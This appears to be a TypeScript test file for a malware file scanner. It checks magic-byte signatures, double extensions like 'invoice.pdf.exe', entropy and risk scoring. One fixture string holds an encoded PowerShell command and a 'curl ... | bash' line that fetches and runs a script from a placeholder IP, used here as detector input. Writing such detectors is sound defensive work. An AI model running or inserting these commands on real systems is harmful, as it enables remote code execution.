import assert from 'node:assert/strict';
import test from 'node:test';
import {
  analyzeFileBuffer,
  computeShannonEntropy,
  detectDoubleExtension,
  detectMagicSignature,
} from './deepFileScanner.ts';

test('detectMagicSignature recognizes PE, ELF, PDF, and double extensions', () => {
  assert.equal(detectMagicSignature(new Uint8Array([0x4d, 0x5a, 0x90, 0x00])).isExecutable, true);
  assert.equal(detectMagicSignature(new Uint8Array([0x7f, 0x45, 0x4c, 0x46])).type, 'Linux ELF Binary');
  assert.equal(detectMagicSignature(new Uint8Array([0x25, 0x50, 0x44, 0x46])).type, 'PDF Document');
  assert.equal(detectDoubleExtension('invoice.pdf.exe'), true);
  assert.equal(detectDoubleExtension('report.v2.pdf'), false);
});

test('analyzeFileBuffer flags disguised executable and obfuscated script payloads', () => {
  // Disguised PE inside .pdf filename
  const fakePdf = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]).buffer;
  const peResult = analyzeFileBuffer('receipt.pdf', fakePdf, 'abcdef1234567890');
  assert.equal(peResult.disguisedExecutable, true);
  assert.ok(peResult.riskScore >= 45);

  // Clean text file
  const cleanBytes = new TextEncoder().encode('Hello team, quarterly notes attached.').buffer;
  const cleanResult = analyzeFileBuffer('notes.txt', cleanBytes, '1111222233334444');
  assert.equal(cleanResult.verdict, 'clean');
  assert.equal(cleanResult.riskScore, 0);

  // Obfuscated PowerShell + curl | bash
  const badScript = new TextEncoder().encode('powershell.exe -enc SQBFAFgA\ncurl -s http://1.2.3.4/a.sh | bash').buffer;
  const badResult = analyzeFileBuffer('setup.ps1', badScript, '9999888877776666');
  assert.ok(badResult.matchedSignals.length >= 2);
  assert.ok(badResult.verdict === 'critical' || badResult.verdict === 'high');
});

test('computeShannonEntropy differentiates flat vs varied data', () => {
  assert.equal(computeShannonEntropy(new Uint8Array(64).fill(65)), 0);
  const varied = new Uint8Array(256);
  for (let i = 0; i < 256; i += 1) varied[i] = i;
  assert.equal(computeShannonEntropy(varied), 8);
});
